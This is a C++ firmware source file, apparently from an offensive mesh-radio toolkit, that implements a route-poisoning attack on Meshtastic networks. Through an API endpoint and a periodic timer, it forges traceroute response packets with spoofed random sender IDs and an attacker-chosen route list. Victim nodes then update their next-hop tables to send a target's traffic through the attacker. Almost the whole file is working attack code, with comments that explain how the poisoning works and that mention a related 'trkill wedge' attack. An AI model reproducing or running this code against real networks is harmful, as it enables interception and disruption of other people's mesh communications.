#include "routepoison.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshpkt.h"
#include "meshtastic/mesh.pb.h"  // meshtastic_RouteDiscovery (upstream shape)

namespace hm {

static RoutePoison *s_inst = nullptr;

void RoutePoison::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("routepoison: stopped by CONTROL/END");
    }
  });
  api.post("/api/tools/routepoison", [](Req &req, Res &res) {
    controlPostBody(CMD_ROUTEPOISON, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void RoutePoison::applyCmd(const uint8_t *data, size_t len) {
  hackmesh_RoutePoison cmd = hackmesh_RoutePoison_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_RoutePoison_fields, &cmd)) {
    logf("routepoison: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("routepoison: stop");
    return;
  }
  if (!cmd.us) {
    logf("routepoison: need 'us' (the id traffic is steered to)");
    return;
  }
  us_ = cmd.us;
  victim_ = cmd.victim;
  target_ = cmd.target;
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  count_ = cmd.count;
  interval_ = cmd.interval_ms ? (int)cmd.interval_ms : 2000;
  active_ = true;
  last_ = 0;  // fire on the next tick
  logf("routepoison: start us=0x%08x victim=0x%08x target=0x%08x count=%d", us_, victim_, target_, count_);
}

void RoutePoison::tick() {
  if (!active_ || !bus_) return;
  uint32_t now = millis();
  if (now - last_ < (uint32_t)interval_) return;
  last_ = now;
  fireOne(esp_random() | 0x80000000u);  // unknown-source response (like trkill)
  if (count_ > 0 && --count_ == 0) active_ = false;
}

void RoutePoison::fireOne(uint32_t from) {
  // A traceroute RESPONSE (request_id set) with an attacker-written route.
  // Every hearer that finds itself in route[] sets next_hop for the nodes
  // after it (and the destination) to the NEXT entry — us. Layout:
  //   route[] = [victim (or a generic "previous hop"), US, target(s)]
  // so the byte after each poisonable node is our low byte.
  meshtastic_RouteDiscovery r = meshtastic_RouteDiscovery_init_zero;
  int i = 0;
  if (victim_) r.route[i++] = victim_;      // the node whose table we poison
  r.route[i++] = us_;                       // the byte they all learn
  if (target_) r.route[i++] = target_;      // steer traffic for this node...
  r.route_count = i;
  uint8_t pl[96];
  pb_ostream_t os = pb_ostream_from_buffer(pl, sizeof(pl));
  if (!pb_encode(&os, meshtastic_RouteDiscovery_fields, &r)) return;

  MeshSendOpts o;
  o.to = victim_ ? victim_ : 0xFFFFFFFFu;  // a "response to" the victim, or flood
  o.from = from;                            // unknown source, like the trkill wedge
  o.channel = channel_;
  o.key = key_;
  o.keyLen = keyLen_;
  o.portnum = 70;                           // TRACEROUTE_APP
  o.payload = pl;
  o.payloadLen = os.bytes_written;
  o.requestId = esp_random();               // nonzero => response path (updateNextHops)
  meshSendPacket(bus_, o);
}

bool routePoisonRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
